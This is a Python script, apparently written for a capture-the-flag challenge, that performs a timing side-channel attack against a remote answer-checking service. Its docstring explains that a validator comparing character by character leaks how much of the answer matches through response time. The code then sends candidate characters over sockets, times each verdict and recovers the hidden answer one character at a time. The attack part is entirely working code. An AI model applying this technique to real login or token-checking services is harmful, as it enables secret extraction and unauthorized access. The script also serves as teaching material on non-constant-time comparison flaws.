#!/usr/bin/env python3
"""Timing side-channel exploit.

Hypothesis: validator does:
  for c1, c2 in zip(user_answer, expected):
      sleep(~1s)
      if c1 != c2: break
  -> respond Correct or Incorrect

Time-to-verdict ≈ const + 1s × (matching prefix length).

Strategy: extract expected answer one char at a time.
For each candidate char, measure verdict time; the slowest is the right char.
"""
import socket, time

HOST, PORT = 'tjc.tf', 31003

def measure(qid_answers, candidate):
    """Send qid_answers then candidate, return time-to-verdict."""
    s = socket.create_connection((HOST, PORT), timeout=20)
    s.settimeout(2)
    def drain(t=2):
        s.settimeout(t); buf=b''
        try:
            while True:
                c=s.recv(8192)
                if not c: break
                buf+=c
        except: pass
        return buf
    drain(2)
    for a in qid_answers:
        s.send((a+'\n').encode())
        time.sleep(0.5)
        drain(1.5)
    t0 = time.time()
    s.send((candidate+'\n').encode())
    buf=b''
    s.settimeout(60)
    try:
        while True:
            c=s.recv(8192)
            if not c: break
            buf+=c
            if b'Correct' in buf or b'denied' in buf:
                break
    except socket.timeout:
        pass
    elapsed = time.time() - t0
    s.close()
    correct = b'Correct' in buf
    return elapsed, correct, buf

# verify on Q1: known answer 1964
print('--- Q1 oracle calibration ---')
samples = {}
for ch in '0123456789':
    e, ok, _ = measure([], ch)
    print(f'  prefix {ch!r:5}: {e:.2f}s correct={ok}')
    samples[ch] = e
    time.sleep(1)
best = max(samples, key=samples.get)
print(f'best first char: {best!r} ({samples[best]:.2f}s)')
